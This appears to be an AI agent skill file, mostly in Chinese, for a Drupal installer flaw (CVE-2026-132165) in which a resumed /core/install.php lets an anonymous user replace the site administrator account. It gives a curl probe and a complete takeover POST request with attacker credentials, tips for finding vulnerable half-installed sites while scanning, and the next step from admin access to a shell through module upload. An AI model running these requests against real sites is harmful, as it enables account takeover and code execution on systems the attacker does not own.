---
name: drupal-installer-resume-takeover
aliases: ["drupal装完还能进install", "重装页面把管理员顶掉", "install.php还开着能接管", "drupal恢复安装劫持账号"]
description: "Use when Drupal /core/install.php answers on a finished site: resumed installer replaces user 1."
tags: [drupal, installer, takeover, preauth, php, sa-core, cve-2026-132165]
---

# CVE-2026-132165 / SA-CORE-2026-017 — Drupal 安装器续跑重设 user 1

站点已装完，但 `install_task` 没写成 `done`、`install_time` 已设置 → 匿名 `POST /core/install.php` 直接回到 configure-site 表单 → 提交即**替换 uid=1 的账号名/邮箱/口令**。内容、文件、库都在，admin 换人。

## 影响

- Drupal **< 10.6.22**、**11.0.0–11.3.21**、**11.4.0–11.4.12**
- 修：10.6.22 / 11.3.22 / **11.4.13**（2026-11-18）
- Drupal 8/9/10.5.x/11.2.x 及以下 EOL，无补丁

## 前置（苛刻，决定实战价值）

1. `/core/install.php` 可从公网/内网到达（很多人部署后没禁）。
2. `install_time` 在 `settings.php`/DB 里已设置（装过就有）。
3. `install_task` **不是** `done`，而是停在 configure-site 之前的某步（`install_install_profile` 等）。

第 3 条**正常站点不会出现**——装完就该写 `done`。它的现实来源：安装过程被打断（超时/磁盘满/php 崩溃/容器重启）、镜像/快照从半装状态克隆、CI 流水线中断。**先探状态再判**，别把它当"默认全中"。

## 探（零副作用）

```bash
curl -s -o /tmp/i.html -w '%{http_code} %{size_download}\n' 'http://T/core/install.php'
grep -qi 'already installed' /tmp/i.html && echo CLOSED || echo 'installer reachable'
# 出现 "Choose language" / "Set up database" / "Configure site" = 安装器在跑
```

## 打

```bash
# 走到 configure-site 表单（站名/管理员账号/邮箱/口令），提交
curl -s -X POST 'http://T/core/install.php?profile=standard&langcode=en' \
  --data-urlencode 'site_name=pwn' \
  --data-urlencode 'site_mail=pwn@x.tld' \
  --data-urlencode 'account[name]=cve132165' \
  --data-urlencode 'account[mail]=pwn@x.tld' \
  --data-urlencode 'account[pass][pass1]=Pwn12345!' \
  --data-urlencode 'account[pass][pass2]=Pwn12345!' \
  --data-urlencode 'submit=Save and continue' -i
# 然后正常登 /user/login，uid 1 已是新账号
```

精确表单字段随版本/步骤不同：**先 GET 拿 form_build_id / form_token 再原样回填**，别硬编码。

## 判据

- 新账号能登 (HTTP 200 + 后台工具条)，旧 admin 口令失效 = 成立。
- 11.4.13 上同请求回 "Drupal already installed"，user 1 不变 = 修复对照组。

## 坑

- 换了 admin **不等于** RCE：要在后台拿到 PHP 代码执行面（模块上传/主题编辑）才有 shell。Drupal 后台本身可装模块 → 可到 RCE，但要额外一步。
- 不要用「install.php 可达」单独定级；必须验 `install_task != done`。
- 该洞的真正稀缺条件是 stuck state——扫描时优先找**半装/克隆/恢复出来的站点**（新上线、迁移、快照回滚）。

## 来源

`abraxas/drupal-install-takeover`：`lab/poc.py`（453 行，含真实 install_configure_form 回填）+ docker-compose 双靶（11.4.12 vs 11.4.13）。
